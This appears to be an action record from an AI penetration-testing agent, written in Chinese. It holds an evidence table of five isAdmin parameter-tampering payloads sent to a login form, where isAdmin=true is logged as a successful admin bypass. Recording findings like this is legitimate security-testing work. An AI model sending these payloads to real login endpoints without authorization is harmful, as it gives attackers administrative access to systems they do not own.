# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 5组结果已明确，输出evidence后收口

## Params

```json
{"@action":"output_evidence","evidence":"## isAdmin参数篡改5组验证结果\n\n| # | Payload | Size | 结果 |\n|---|---------|------|------|\n| 1 | username=admin\u0026password=admin\u0026isAdmin=true | 3311 | **绕过成功** |\n| 2 | username=admin\u0026password=admin\u0026isAdmin=1 | 3223 | 失败（与基线相同） |\n| 3 | username=admin\u0026password=admin\u0026isAdmin=True | 3223 | 失败（大小写敏感，仅小写true有效） |\n| 4 | username=admin\u0026password=admin\u0026isAdmin=false | 3223 | 对照组，失败 |\n| 5 | username[]=admin\u0026password[]=admin\u0026isAdmin[]=true | 3223 | 数组注入失败 |\n\n结论：仅小写字符串 `true` 触发绕过，后端使用严格字符串比较（非PHP松散==），或显式判断 `$_POST['isAdmin'] === 'true'`。","human_readable_thought":"5组结果已明确，输出evidence后收口","identifier":"isadmin_tamper_results","next_movements":[{"content":"isAdmin 5组参数篡改验证完成，仅true字符串命中绕过","id":"isadmin_5groups_done","op":"add"}]}
```

